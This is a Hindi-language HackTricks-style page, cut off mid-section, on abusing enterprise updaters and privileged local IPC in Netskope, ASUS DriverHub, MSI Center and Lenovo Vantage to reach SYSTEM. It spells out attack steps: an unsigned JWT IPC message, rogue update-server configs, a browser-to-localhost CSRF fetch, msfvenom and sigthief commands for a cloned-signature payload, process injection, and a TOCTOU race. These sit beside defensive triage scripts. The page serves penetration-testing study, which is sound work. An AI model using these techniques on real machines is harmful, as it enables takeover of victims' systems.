# <span class="translation-source-anchor" id="abusing-enterprise-auto-updaters-and-privileged-ipc-eg-netskope-asus--msi"></span>एंटरप्राइज़ ऑटो-अपडेटर और विशेषाधिकार-प्राप्त IPC का दुरुपयोग (जैसे, Netskope, ASUS और MSI)

{{#include ../../banners/hacktricks-training.md}}

यह पृष्ठ Windows के स्थानीय विशेषाधिकार-वृद्धि हमलों की एक श्रेणी का सामान्यीकरण करता है, जो एंटरप्राइज़ एंडपॉइंट एजेंटों और अपडेटरों में पाए गए हैं। ये कम बाधाओं वाला IPC इंटरफ़ेस और विशेषाधिकार-प्राप्त अपडेट प्रक्रिया उपलब्ध कराते हैं। इसका एक प्रतिनिधि उदाहरण Windows के लिए Netskope Client < R129 (CVE-2025-0309) है, जहाँ कम विशेषाधिकार वाला उपयोगकर्ता नामांकन को हमलावर-नियंत्रित सर्वर पर भेजने के लिए बाध्य कर सकता है और फिर एक दुर्भावनापूर्ण MSI पहुँचा सकता है, जिसे SYSTEM सेवा इंस्टॉल करती है।<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

मिलते-जुलते उत्पादों के विरुद्ध दोबारा इस्तेमाल किए जा सकने वाले मुख्य विचार:
- पुनः नामांकन या पुनः कॉन्फ़िगरेशन को हमलावर के सर्वर की ओर मोड़ने के लिए विशेषाधिकार-प्राप्त सेवा के localhost IPC का दुरुपयोग करें।
- विक्रेता के अपडेट एंडपॉइंट लागू करें, एक दुष्ट Trusted Root CA पहुँचाएँ और अपडेटर को किसी दुर्भावनापूर्ण, “हस्ताक्षरित” पैकेज की ओर निर्देशित करें।
- कमज़ोर हस्ताक्षरकर्ता जाँच (CN की अनुमति-सूचियाँ), वैकल्पिक डाइजेस्ट फ़्लैग और ढीली MSI प्रॉपर्टी का लाभ उठाएँ।
- यदि IPC “एन्क्रिप्टेड” है, तो रजिस्ट्री में संग्रहीत, विश्व-पठनीय मशीन पहचानकर्ताओं से कुंजी/IV निकालें।
- यदि सेवा कॉल करने वालों को इमेज पथ/प्रोसेस नाम से सीमित करती है, तो अनुमति-सूची में शामिल प्रोसेस में कोड इंजेक्ट करें, या किसी प्रोसेस को सस्पेंड अवस्था में शुरू करके थ्रेड-कॉन्टेक्स्ट में न्यूनतम बदलाव के ज़रिए अपनी DLL लोड करें।

PIN या अन्य एप्लिकेशन क्रेडेंशियल की आवश्यकता होने पर भी, कस्टम स्थानीय TCP सेवाओं की पहचान और इनपुट-सीमा की उसी तरह समीक्षा करें। लिसनर को उसके प्रोसेस और प्रभावी सेवा खाते से जोड़ें, फिर सटीक रूप से तैनात बाइनरी/संस्करण की जाँच करें। यह भी देखें कि कॉलर-नियंत्रित फ़ील्ड को फ़िक्स्ड बफ़र में कॉपी करने या चाइल्ड-प्रोसेस कमांड बनाने से पहले उनकी लंबाई जाँची जाती है या नहीं। [Microsoft की बफ़र ओवररन संबंधी मार्गदर्शिका](https://learn.microsoft.com/en-us/windows/win32/secbp/avoiding-buffer-overruns) बताती है कि विशेषाधिकार-प्राप्त नेटिव कोड में बिना जाँचे बाहरी इनपुट खतरनाक क्यों है। सिर्फ़ लूपबैक लिसनर, हार्डकोडेड क्रेडेंशियल या प्रोसेस नाम से मेमोरी करप्शन या SYSTEM के रूप में निष्पादन साबित नहीं होता; पहुँच-क्षमता, प्राधिकरण, कोड पथ और सुरक्षा उपाय अलग-अलग शर्तें हैं। नियमित गणना को निष्क्रिय रखें; लाइव सेवा को क्रैश कराने लायक लंबे इनपुट न भेजें।

---
## <span class="translation-source-anchor" id="1-forcing-enrollment-to-an-attacker-server-via-localhost-ipc"></span>1) localhost IPC के ज़रिए नामांकन को हमलावर के सर्वर पर भेजने के लिए बाध्य करना

कई एजेंटों में एक यूज़र-मोड UI प्रोसेस होता है, जो localhost TCP पर JSON का उपयोग करके SYSTEM सेवा से संवाद करता है।

Netskope में देखा गया:
- UI: stAgentUI (कम इंटीग्रिटी) ↔ सेवा: stAgentSvc (SYSTEM)
- IPC कमांड ID 148: IDP_USER_PROVISIONING_WITH_TOKEN

शोषण की प्रक्रिया:
1) ऐसा JWT नामांकन टोकन बनाएँ, जिसके क्लेम बैकएंड होस्ट (जैसे, AddonUrl) को नियंत्रित करें। हस्ताक्षर की आवश्यकता हटाने के लिए alg=None का उपयोग करें।
2) अपने JWT और टेनेंट नाम के साथ प्रोविज़निंग कमांड लागू करने वाला IPC संदेश भेजें:

```json
{
  "148": {
    "idpTokenValue": "<JWT with AddonUrl=attacker-host; header alg=None>",
    "tenantName": "TestOrg"
  }
}
```

3) सेवा नामांकन/कॉन्फ़िगरेशन के लिए आपके दुष्ट सर्वर से संपर्क करना शुरू कर देती है, उदाहरण के लिए:
- /v1/externalhost?service=enrollment
- /config/user/getbrandingbyemail

Notes:
- यदि कॉलर सत्यापन पाथ/नाम-आधारित है, तो अनुरोध किसी अनुमति-सूची में शामिल विक्रेता बाइनरी से शुरू करें (देखें §4)।<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="network-exposed-management-ipc"></span>नेटवर्क के सामने उजागर प्रबंधन IPC

यह विश्वास सीमा हमेशा केवल लोकलहोस्ट तक सीमित नहीं होती। रिपोर्ट किए गए MyReport Updater 2.1.1 मामले में, एक `LocalSystem` सेवा सभी इंटरफ़ेस पर सुन रही थी और संदर्भ होस्ट, पोर्ट तथा संचालन मोड में बिना प्रमाणीकरण वाला gRPC कॉन्फ़िगरेशन परिवर्तन स्वीकार कर रही थी। दूरस्थ रूपांतर के लिए, लिसनर तक नेटवर्क पहुँच और सेवा से चुने गए संदर्भ तक आउटबाउंड पहुँच—दोनों आवश्यक थे। इनका आकलन इस बात से अलग करें कि बाद का पैकेज फ़्लो फ़ाइल-लेखन सीमा पार कर सकता है या नहीं।<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-hijacking-the-update-channel-to-run-code-as-system"></span>2) अपडेट चैनल को हाईजैक करके SYSTEM के रूप में कोड चलाना

क्लाइंट के आपके सर्वर से बात करने के बाद, अपेक्षित एंडपॉइंट लागू करें और उसे हमलावर के MSI की ओर निर्देशित करें। सामान्य क्रम:

1) /v2/config/org/clientconfig → बहुत कम अपडेटर अंतराल वाला JSON कॉन्फ़िगरेशन लौटाएँ, उदाहरण के लिए:
```json
{
  "clientUpdate": { "updateIntervalInMin": 1 },
  "check_msi_digest": false
}
```
2) /config/ca/cert → PEM CA प्रमाणपत्र लौटाएँ। सेवा इसे Local Machine Trusted Root स्टोर में इंस्टॉल करती है।
3) /v2/checkupdate → दुर्भावनापूर्ण MSI और नकली संस्करण की ओर संकेत करने वाला मेटाडेटा दें।

वास्तविक दुनिया में देखी गई आम जाँचों को दरकिनार करना:
- साइनर CN अनुमति-सूची: सेवा शायद केवल यह जाँचती है कि Subject CN “netSkope Inc” या “Netskope, Inc.” के बराबर है। आपका दुष्ट CA इस CN वाला लीफ़ जारी करके MSI पर हस्ताक्षर कर सकता है।
- CERT_DIGEST प्रॉपर्टी: CERT_DIGEST नाम की एक हानिरहित MSI प्रॉपर्टी शामिल करें। इंस्टॉल के समय कोई प्रवर्तन नहीं होता।
- वैकल्पिक डाइजेस्ट प्रवर्तन: कॉन्फ़िगरेशन फ़्लैग (जैसे, check_msi_digest=false) अतिरिक्त क्रिप्टोग्राफ़िक सत्यापन को निष्क्रिय कर देता है।

नतीजा: SYSTEM सेवा आपका MSI
C:\ProgramData\Netskope\stAgent\data\*.msi
से इंस्टॉल करती है और NT AUTHORITY\SYSTEM के रूप में मनमाना कोड चलाती है।<sup>[[1]](#references)[[2]](#references)</sup>

पैच को दरकिनार करने की सीख: यदि कोई विक्रेता अपडेट स्रोत को क्रिप्टोग्राफ़िक रूप से प्रमाणित करने के बजाय कुछ “विश्वसनीय” डोमेन की अनुमति-सूची बनाकर जवाब देता है, तो विक्रेता के स्वामित्व वाले ऐसे रीडायरेक्टर या रिवर्स प्रॉक्सी खोजें जिनसे ट्रैफ़िक को अब भी अपनी इच्छानुसार निर्देशित किया जा सके। Netskope के मामले में, बाद के सार्वजनिक शोध से पता चला कि R129-युग की अनुमति-सूची का दुरुपयोग अब भी `rproxy.goskope.com` के ज़रिए किया जा सकता था, जो हमलावर-नियंत्रित Azure App Service सामग्री को प्रॉक्सी करता था। होस्टनेम अनुमति-सूचियों को एक छोटी बाधा समझें, विश्वास सीमा नहीं।<sup>[[14]](#references)</sup>

एक और विफलता-प्रकार है **आंतरिक रूप से संगत, लेकिन अप्रमाणित पैकेज मेटाडेटा**। MyReport मामले में, हमलावर-नियंत्रित संदर्भ ने एक संशोधित आर्काइव परोसा, जबकि एक मध्यस्थ ने विक्रेता के MD5 डाइजेस्ट और आकार के जवाबों को अपडेटर तक पहुँचने से पहले बदल दिया। इन मानों का मिलान करने से जवाबों की संगति जाँची गई, विक्रेता का स्रोत नहीं; MD5 कोलिज़न की ज़रूरत नहीं थी। कॉलर द्वारा चुनी गई इंस्टॉलेशन डायरेक्टरी ने विशेषाधिकार-युक्त एक्सट्रैक्शन को फ़ाइल-लेखन सीमा बना दिया। इसके परिणामस्वरूप मिलने वाला DLL-लोडिंग प्रिमिटिव, [मनमाने फ़ाइल लेखन को DLL हाईजैकिंग में जोड़ना](dll-hijacking/#chaining-an-arbitrary-file-write-into-a-missing-dll-hijack) के अंतर्गत शामिल है।<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="3-forging-encrypted-ipc-requests-when-present"></span>3) एन्क्रिप्टेड IPC अनुरोध तैयार करना (यदि मौजूद हों)

R127 से, Netskope ने IPC JSON को encryptData फ़ील्ड में लपेटा, जो Base64 जैसा दिखता है। रिवर्स इंजीनियरिंग से पता चला कि इसमें AES का उपयोग होता है और कुंजी/IV, रजिस्ट्री की उन वैल्यू से निकाले जाते हैं जिन्हें कोई भी उपयोगकर्ता पढ़ सकता है:
- कुंजी = HKLM\SOFTWARE\NetSkope\Provisioning\nsdeviceidnew
- IV  = HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProductID

हमलावर एन्क्रिप्शन को दोबारा बना सकते हैं और किसी मानक उपयोगकर्ता खाते से वैध एन्क्रिप्टेड कमांड भेज सकते हैं।<sup>[[1]](#references)[[2]](#references)</sup> सामान्य सुझाव: यदि कोई एजेंट अचानक अपने IPC को “एन्क्रिप्ट” करने लगे, तो HKLM के अंतर्गत डिवाइस ID, प्रोडक्ट GUID और इंस्टॉल ID को सामग्री के रूप में खोजें।

---
## <span class="translation-source-anchor" id="4-bypassing-ipc-caller-allow-lists-pathname-checks"></span>4) IPC कॉलर की अनुमति-सूचियों को बायपास करना (पाथ/नाम जाँच)

कुछ सेवाएँ TCP कनेक्शन का PID पता करके और इमेज पाथ/नाम की तुलना Program Files के अंतर्गत मौजूद अनुमति-सूची में शामिल विक्रेता बाइनरी (जैसे stagentui.exe, bwansvc.exe, epdlp.exe) से करके पीयर को प्रमाणित करने की कोशिश करती हैं।

बायपास के दो व्यावहारिक तरीके:
- अनुमति-सूची में शामिल किसी प्रोसेस (जैसे nsdiag.exe) में DLL इंजेक्ट करें और उसी के भीतर से IPC प्रॉक्सी करें।
- अनुमति-सूची में शामिल बाइनरी को सस्पेंडेड मोड में शुरू करें और CreateRemoteThread के बिना अपनी प्रॉक्सी DLL को बूटस्ट्रैप करें (देखें §5), ताकि ड्राइवर द्वारा लागू किए गए छेड़छाड़-रोधी नियम पूरे हों।<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="5-tamper-protection-friendly-injection-suspended-process--ntcontinue-patch"></span>5) छेड़छाड़-सुरक्षा के अनुकूल इंजेक्शन: सस्पेंडेड प्रोसेस + NtContinue पैच

उत्पादों में अक्सर एक मिनीफ़िल्टर/OB कॉलबैक ड्राइवर (जैसे Stadrv) होता है, जो संरक्षित प्रोसेस के हैंडल से खतरनाक अधिकार हटा देता है:
- प्रोसेस: PROCESS_TERMINATE, PROCESS_CREATE_THREAD, PROCESS_VM_READ, PROCESS_DUP_HANDLE, PROCESS_SUSPEND_RESUME हटाता है
- थ्रेड: THREAD_GET_CONTEXT, THREAD_QUERY_LIMITED_INFORMATION, THREAD_RESUME, SYNCHRONIZE तक सीमित करता है

इन पाबंदियों का पालन करने वाला एक भरोसेमंद यूज़र-मोड लोडर:
1) CREATE_SUSPENDED के साथ किसी विक्रेता बाइनरी का CreateProcess करें।
2) वे हैंडल प्राप्त करें जिनकी आपको अब भी अनुमति है: प्रोसेस पर PROCESS_VM_WRITE | PROCESS_VM_OPERATION, और THREAD_GET_CONTEXT/THREAD_SET_CONTEXT वाला थ्रेड हैंडल (या, यदि आप ज्ञात RIP पर कोड पैच करते हैं, तो केवल THREAD_RESUME)।
3) ntdll!NtContinue (या अन्य शुरुआती, निश्चित रूप से मैप किए गए थंक) को एक छोटे स्टब से ओवरराइट करें, जो आपकी DLL के पाथ पर LoadLibraryW कॉल करे और फिर वापस लौट जाए।
4) अपने स्टब को प्रोसेस के भीतर चलाने और अपनी DLL लोड करने के लिए ResumeThread करें।

चूँकि आपने पहले से संरक्षित प्रोसेस पर PROCESS_CREATE_THREAD या PROCESS_SUSPEND_RESUME का उपयोग नहीं किया (आपने इसे बनाया था), इसलिए ड्राइवर की नीति पूरी होती है।<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="6-practical-tooling"></span>6) व्यावहारिक टूलिंग
- NachoVPN (Netskope प्लगइन) एक rogue CA और दुर्भावनापूर्ण MSI साइनिंग को स्वचालित करता है तथा आवश्यक एंडपॉइंट उपलब्ध कराता है: /v2/config/org/clientconfig, /config/ca/cert, /v2/checkupdate।<sup>[[3]](#references)</sup>
- UpSkope एक कस्टम IPC क्लाइंट है, जो मनमाने (वैकल्पिक रूप से AES-एन्क्रिप्टेड) IPC संदेश तैयार करता है और अनुमति-सूची में शामिल बाइनरी से शुरू करने के लिए सस्पेंडेड-प्रोसेस इंजेक्शन भी शामिल करता है।<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="7-fast-triage-workflow-for-unknown-updateripc-surfaces"></span>7) अज्ञात updater/IPC सतहों के लिए त्वरित ट्रायेज़ वर्कफ़्लो

किसी नए एंडपॉइंट एजेंट या मदरबोर्ड के “हेल्पर” सूट का सामना होने पर, एक त्वरित कार्यप्रवाह आम तौर पर यह पता लगाने के लिए पर्याप्त होता है कि क्या आपके सामने प्रिविलेज एस्केलेशन का एक आशाजनक लक्ष्य है:<sup>[[6]](#references)</sup>

1) लूपबैक लिसनर की सूची बनाएँ और उनका संबंध विक्रेता की प्रक्रियाओं से जोड़ें:

```powershell
Get-NetTCPConnection -State Listen |
  Where-Object {$_.LocalAddress -in @('127.0.0.1', '::1', '0.0.0.0', '::')} |
  Select-Object LocalAddress,LocalPort,OwningProcess,
    @{n='Process';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}}
```

2) संभावित नामित पाइप की सूची बनाएँ:

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String -Pattern 'asus|msi|razer|acer|agent|update'
```

3) प्लग-इन आधारित IPC सर्वरों द्वारा इस्तेमाल किए जाने वाले रजिस्ट्री-आधारित रूटिंग डेटा की जाँच करें:

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\MSI\MSI Center\Component' |
  Select-Object PSChildName
```

4) पहले यूज़र-मोड क्लाइंट से एंडपॉइंट नाम, JSON कुंजियाँ और कमांड ID निकालें। पैक किए गए Electron/.NET फ्रंटएंड अक्सर पूरा स्कीमा उजागर कर देते हैं:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.js','C:\Program Files\Vendor\**\*.dll' `
  -Pattern '127.0.0.1|localhost|UpdateApp|checkupdate|NamedPipe|LaunchProcess|Origin'
```

5) वास्तविक ट्रस्ट प्रेडिकेट खोजें, केवल उस कोड पथ को नहीं जो अंततः प्रक्रिया लॉन्च करता है:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.exe','C:\Program Files\Vendor\**\*.dll','C:\Program Files\Vendor\**\*.js' `
  -Pattern 'WinVerifyTrust|CryptQueryObject|Origin|Referer|Subject|CN=|ExecuteTask|LaunchProcess|CreateProcessAsUser'
```

इन पैटर्न को प्राथमिकता दें:
- `CryptQueryObject`/सर्टिफ़िकेट पार्सिंग के साथ `WinVerifyTrust` न होना आम तौर पर बताता है कि “सर्टिफ़िकेट मौजूद है” को “सर्टिफ़िकेट विश्वसनीय है” मान लिया गया था, जिससे सर्टिफ़िकेट क्लोनिंग या अन्य नकली हस्ताक्षरकर्ता वाली तरकीबें संभव हो जाती हैं।
- `Origin`, `Referer`, डाउनलोड URL, प्रक्रिया नाम या हस्ताक्षरकर्ता CN पर सबस्ट्रिंग/प्रत्यय की जाँच प्रमाणीकरण नहीं है। `contains(".vendor.com")` का दुरुपयोग आम तौर पर हमलावर के नियंत्रण वाले मिलते-जुलते डोमेन से किया जा सकता है।
- अगर कम विशेषाधिकार वाला GUI तय करता है कि “फ़ाइल विश्वसनीय है” और SYSTEM ब्रोकर केवल उस नतीजे का इस्तेमाल करता है, तो क्लाइंट-साइड DLL/JS को पैच करना या फिर से लागू करना अक्सर सुरक्षा सीमा को पूरी तरह दरकिनार कर देता है (Razer-शैली का विभाजित सत्यापन)।
- अगर ब्रोकर किसी पेलोड को `%TEMP%`/`C:\Windows\Temp` में कॉपी करता है और फिर उसी पथ से उसका सत्यापन या शेड्यूलिंग करता है, तो तुरंत TOCTOU प्रतिस्थापन की संभावित समय-खिड़कियों और ऐसे सहोदर प्लग-इन मॉड्यूल की जाँच करें जो कमज़ोर जाँच वाले वैकल्पिक `ExecuteTask()` रैपर उपलब्ध कराते हों।<sup>[[6]](#references)</sup>

नामित पाइप पर बहुत निर्भर लक्ष्यों के लिए, प्रोटोकॉल को विस्तार से रिवर्स-इंजीनियर करना शुरू करने से पहले कमज़ोर DACL और दूर से पहुँच योग्य पाइप पहचानने का PipeViewer एक त्वरित तरीका है।<sup>[[11]](#references)</sup>

अगर लक्ष्य कॉल करने वालों की पुष्टि केवल PID, इमेज पथ या प्रक्रिया नाम से करता है, तो इसे सुरक्षा सीमा के बजाय एक छोटी अड़चन मानें: वैध क्लाइंट में इंजेक्ट करना या अनुमति-सूची वाली प्रक्रिया से कनेक्शन बनाना अक्सर सर्वर की जाँच पास करने के लिए पर्याप्त होता है। विशेष रूप से नामित पाइप के लिए, [क्लाइंट प्रतिरूपण और पाइप के दुरुपयोग पर यह पृष्ठ](named-pipe-client-impersonation.md) इस तकनीक को अधिक विस्तार से समझाता है।

विशेषाधिकार प्राप्त **क्लीनअप या रिस्टोर ब्रोकर** के लिए, पाइप ACL के साथ-साथ पथ की ट्रस्ट सीमा की भी जाँच करें। कम विशेषाधिकार वाला कॉलर साझा डायरेक्टरी में रिस्टोर का गंतव्य चुन सकता है या स्टेज किए गए बैकअप आर्टिफ़ैक्ट का नाम बदल सकता है, भले ही सेवा एक्ज़ीक्यूटेबल और उसकी इंस्टॉलेशन डायरेक्टरी सुरक्षित हों। अलग-अलग पुष्टि करें कि कॉलर रिस्टोर कमांड तक पहुँच सकता है, सटीक स्टेज किए गए इनपुट या फ़ाइलनाम को बदल सकता है, ब्रोकर उच्चतर पहचान के तहत चलता है, और उसका रिस्टोर ऑपरेशन वास्तव में चुने गए सुरक्षित पथ पर लिखता है। केवल लिखने योग्य स्टेजिंग डायरेक्टरी या पढ़ी जा सकने वाली पाइप से मनमाने विशेषाधिकार-प्राप्त लेखन की पुष्टि नहीं होती; गंतव्य मैपिंग और सेवा के व्यवहार की कोड समीक्षा या नियंत्रित परीक्षण आवश्यक है। निष्क्रिय सूचीकरण के दौरान कोई अज्ञात क्लीनअप कमांड न चलाएँ, क्योंकि इससे उपयोगकर्ता की फ़ाइलें मिट सकती हैं।

---
## <span class="translation-source-anchor" id="8-modular-add-in-brokers-authenticated-only-by-vendor-signatures-lenovo-vantage-pattern"></span>8) केवल विक्रेता के हस्ताक्षरों से प्रमाणित मॉड्यूलर ऐड-इन ब्रोकर (Lenovo Vantage पैटर्न)

खोजने लायक एक नया रूप **हस्ताक्षरित-क्लाइंट RPC ब्रोकर** है: कम विशेषाधिकार वाली Lenovo-हस्ताक्षरित डेस्कटॉप प्रक्रिया SYSTEM सेवा से बात करती है, और सेवा JSON कमांड को `%ProgramData%` के अंतर्गत XML-वर्णित ऐड-इन के समूह तक रूट करती है। एक बार किसी भी स्वीकृत हस्ताक्षरित क्लाइंट के **भीतर कोड निष्पादन हासिल हो जाने पर**, हर `runas="system"` कॉन्ट्रैक्ट आपके हमले की सतह का हिस्सा बन जाता है।<sup>[[15]](#references)</sup>

Lenovo Vantage पर शोध में देखी गई उच्च-मूल्य वाली तकनीकें:
- **कॉलर पर केवल इसलिए भरोसा करना कि उस पर विक्रेता के हस्ताक्षर हैं**: शोधकर्ताओं ने Lenovo-हस्ताक्षरित EXE को लिखने योग्य डायरेक्टरी में कॉपी करके और DLL साइड-लोड (`profapi.dll`) को सफल बनाकर प्रमाणीकृत संदर्भ तक पहुँच बनाई, जिससे पहले से विश्वसनीय क्लाइंट के भीतर मनमाना कोड चल गया।
- **मैनिफ़ेस्ट-आधारित अटैक सरफेस की खोज**: ऐड-इन `C:\ProgramData\Lenovo\Vantage\Addins\*.xml` के अंतर्गत घोषित होते हैं; कई कॉन्ट्रैक्ट `SYSTEM` के रूप में चलते हैं, इसलिए इन मैनिफ़ेस्ट की सूची बनाना अक्सर ब्रोकर को खुद रिवर्स इंजीनियर करने की तुलना में वास्तविक विशेषाधिकार-प्राप्त क्रियाओं का तेज़ी से पता लगा देता है।
- **प्रमाणीकृत चैनल के पीछे प्रति-कमांड बग**: भरोसेमंद क्लाइंट के अंदर पहुँचने के बाद, सार्वजनिक शोध में अपडेट/इंस्टॉल क्रियाओं में पाथ-ट्रैवर्सल और रेस कंडीशन, विशेषाधिकार-प्राप्त सेटिंग्स डेटाबेस में रॉ-SQL का दुरुपयोग, और सबस्ट्रिंग-आधारित रजिस्ट्री पाथ जाँचें मिलीं, जिनसे इच्छित हाइव के बाहर लिखना संभव हुआ।

लक्ष्य पर उपयोगी टोही:

```powershell
Get-ChildItem "$env:ProgramData\Lenovo\Vantage\Addins" -Filter *.xml |
  Select-String -Pattern 'runas="system"|<name>|<namespace>'
```

```powershell
Select-String -Path 'C:\Program Files\Lenovo\**\*.dll','C:\Program Files\Lenovo\**\*.exe' `
  -Pattern 'contract|command|payload|DeleteTable|DeleteSetting|Set-KeyChildren|DownloadAndInstallAppComponent|InstallOnly'
```

व्यावहारिक निष्कर्ष: जब भी कोई हेल्पर सूट ऐसा ब्रोकर उपलब्ध कराए जो पहले **कॉलर प्रोसेस** को प्रमाणित करता हो और उसके बाद ही दर्जनों प्लग-इन/ऐड-इन कमांड चलाता हो, तो केवल सामने के ट्रस्ट चेक को बायपास करने के बाद रुकें नहीं। मैनिफ़ेस्ट/कॉन्ट्रैक्ट तालिका निकालें और हर उच्च-विशेषाधिकार वाली क्रिया को अलग-अलग फ़ज़ करें; प्रमाणीकृत चैनल में आम तौर पर कई दूसरे चरण के बग छिपे होते हैं।

---
## <span class="translation-source-anchor" id="1-browser-to-localhost-csrf-against-privileged-http-apis-asus-driverhub"></span>1) विशेषाधिकार-प्राप्त HTTP API के विरुद्ध ब्राउज़र-से-लोकलहोस्ट CSRF (ASUS DriverHub)

DriverHub में 127.0.0.1:53000 पर एक यूज़र-मोड HTTP सेवा (ADU.exe) आती है, जो https://driverhub.asus.com. से आने वाली ब्राउज़र कॉल की अपेक्षा करती है Origin फ़िल्टर, Origin हेडर और `/asus/v1.0/*` द्वारा उजागर किए गए डाउनलोड URL में `string_contains(".asus.com")` जाँच भर करता है। इसलिए हमलावर के नियंत्रण वाला कोई भी होस्ट, जैसे `https://driverhub.asus.com.attacker.tld`, जाँच में पास हो जाता है और JavaScript से स्थिति बदलने वाले अनुरोध भेज सकता है।<sup>[[6]](#references)</sup> देखें अतिरिक्त बायपास तरीकों के लिए [CSRF की मूल बातें](../../pentesting-web/csrf-cross-site-request-forgery.md)।

व्यावहारिक तरीका:
1) ऐसा डोमेन रजिस्टर करें जिसमें `.asus.com` शामिल हो और वहाँ एक दुर्भावनापूर्ण वेबपेज होस्ट करें।
2) `fetch` या XHR का उपयोग करके `http://127.0.0.1:53000` पर किसी विशेषाधिकार-प्राप्त एंडपॉइंट (जैसे `Reboot`, `UpdateApp`) को कॉल करें।
3) हैंडलर द्वारा अपेक्षित JSON बॉडी भेजें – पैक की गई फ्रंटएंड JS नीचे स्कीमा दिखाती है।

```javascript
fetch("http://127.0.0.1:53000/asus/v1.0/Reboot", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ Event: [{ Cmd: "Reboot" }] })
});
```

नीचे दिखाया गया PowerShell CLI भी तब सफल होता है, जब Origin हेडर को भरोसेमंद मान पर स्पूफ़ किया जाए:

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:53000/asus/v1.0/Reboot" -Method Post \
  -Headers @{Origin="https://driverhub.asus.com"; "Content-Type"="application/json"} \
  -Body (@{Event=@(@{Cmd="Reboot"})}|ConvertTo-Json)
```

इसलिए हमलावर साइट पर ब्राउज़र की कोई भी विज़िट 1-क्लिक (या `onload` के ज़रिए 0-क्लिक) लोकल CSRF बन जाती है, जो SYSTEM हेल्पर को काम करवाती है।

---
## <span class="translation-source-anchor" id="2-insecure-code-signing-verification--certificate-cloning-asus-updateapp"></span>2) असुरक्षित कोड-साइनिंग सत्यापन और प्रमाणपत्र क्लोनिंग (ASUS UpdateApp)

`/asus/v1.0/UpdateApp` JSON बॉडी में परिभाषित मनमाने एक्ज़ीक्यूटेबल डाउनलोड करता है और उन्हें `C:\ProgramData\ASUS\AsusDriverHub\SupportTemp` में कैश करता है। डाउनलोड URL सत्यापन में वही सबस्ट्रिंग लॉजिक दोबारा इस्तेमाल होता है, इसलिए `http://updates.asus.com.attacker.tld:8000/payload.exe` स्वीकार कर लिया जाता है। डाउनलोड के बाद, ADU.exe केवल यह जाँचता है कि PE में सिग्नेचर मौजूद है और Subject स्ट्रिंग ASUS से मेल खाती है, फिर उसे चलाता है – न `WinVerifyTrust`, न चेन सत्यापन।

इस तरीके को हथियार बनाने के लिए:
1) एक पेलोड बनाएँ (जैसे `msfvenom -p windows/exec CMD=notepad.exe -f exe -o payload.exe`)।
2) उसमें ASUS के साइनर का क्लोन बनाएँ (जैसे `python sigthief.py -i ASUS-DriverHub-Installer.exe -t payload.exe -o pwn.exe`)।
3) `.asus.com` जैसे दिखने वाले डोमेन पर `pwn.exe` होस्ट करें और ऊपर बताए गए ब्राउज़र CSRF से UpdateApp ट्रिगर करें।

चूँकि Origin और URL फ़िल्टर दोनों सबस्ट्रिंग पर आधारित हैं और साइनर जाँच केवल स्ट्रिंग की तुलना करती है, DriverHub हमलावर की बाइनरी को अपने उन्नत अधिकारों वाले संदर्भ में डाउनलोड करके चलाता है।<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk"></span>1) अपडटेर के कॉपी/एक्ज़ीक्यूट पथों में TOCTOU (MSI Center CMD_AutoUpdateSDK)

MSI Center की SYSTEM सेवा एक TCP प्रोटोकॉल उपलब्ध कराती है, जिसमें हर फ़्रेम का प्रारूप `4-byte ComponentID || 8-byte CommandID || ASCII arguments` होता है। मुख्य कंपोनेंट (Component ID `0f 27 00 00`) में `CMD_AutoUpdateSDK = {05 03 01 08 FF FF FF FC}` शामिल है। इसका हैंडलर:
1) दिए गए एक्ज़ीक्यूटेबल को `C:\Windows\Temp\MSI Center SDK.exe` में कॉपी करता है।
2) `CS_CommonAPI.EX_CA::Verify` के ज़रिए हस्ताक्षर की पुष्टि करता है (सर्टिफ़िकेट का subject “MICRO-STAR INTERNATIONAL CO., LTD.” के बराबर होना चाहिए और `WinVerifyTrust` सफल होना चाहिए)।
3) एक शेड्यूल्ड टास्क बनाता है, जो अस्थायी फ़ाइल को हमलावर के नियंत्रण वाले arguments के साथ SYSTEM के रूप में चलाता है।

पुष्टि और `ExecuteTask()` के बीच कॉपी की गई फ़ाइल लॉक नहीं होती। हमलावर यह कर सकता है:
- एक वैध MSI-साइन की गई बाइनरी की ओर इशारा करते हुए Frame A भेजना (इससे हस्ताक्षर जाँच सफल होना और टास्क कतार में लगना सुनिश्चित होता है)।
- इसके साथ दुर्भावनापूर्ण पेलोड की ओर इशारा करने वाले बार-बार के Frame B संदेशों की दौड़ लगाना, ताकि पुष्टि पूरी होते ही `MSI Center SDK.exe` को ओवरराइट किया जा सके।

शेड्यूलर के चलने पर, मूल फ़ाइल की पुष्टि हो चुकी होने के बावजूद, वह ओवरराइट किए गए पेलोड को SYSTEM के रूप में चलाता है। भरोसेमंद तरीके से इसका दुरुपयोग करने के लिए दो goroutine/thread से CMD_AutoUpdateSDK को तब तक बार-बार भेजा जाता है, जब तक TOCTOU विंडो का फायदा न मिल जाए।<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-abusing-custom-system-level-ipc--impersonation-msi-center--acer-control-centre"></span>2) कस्टम SYSTEM-स्तरीय IPC और प्रतिरूपण का दुरुपयोग (MSI Center + Acer Control Centre)

### <span class="translation-source-anchor" id="msi-center-tcp-command-sets"></span>MSI Center के TCP कमांड सेट
- `MSI.CentralServer.exe` द्वारा लोड किए गए हर प्लगइन/DLL को एक Component ID मिलता है, जो `HKLM\SOFTWARE\MSI\MSI_CentralServer` में संग्रहित होती है। फ़्रेम के पहले 4 बाइट उस कंपोनेंट को चुनते हैं, जिससे हमलावर कमांड को मनचाहे मॉड्यूल तक पहुँचा सकते हैं।
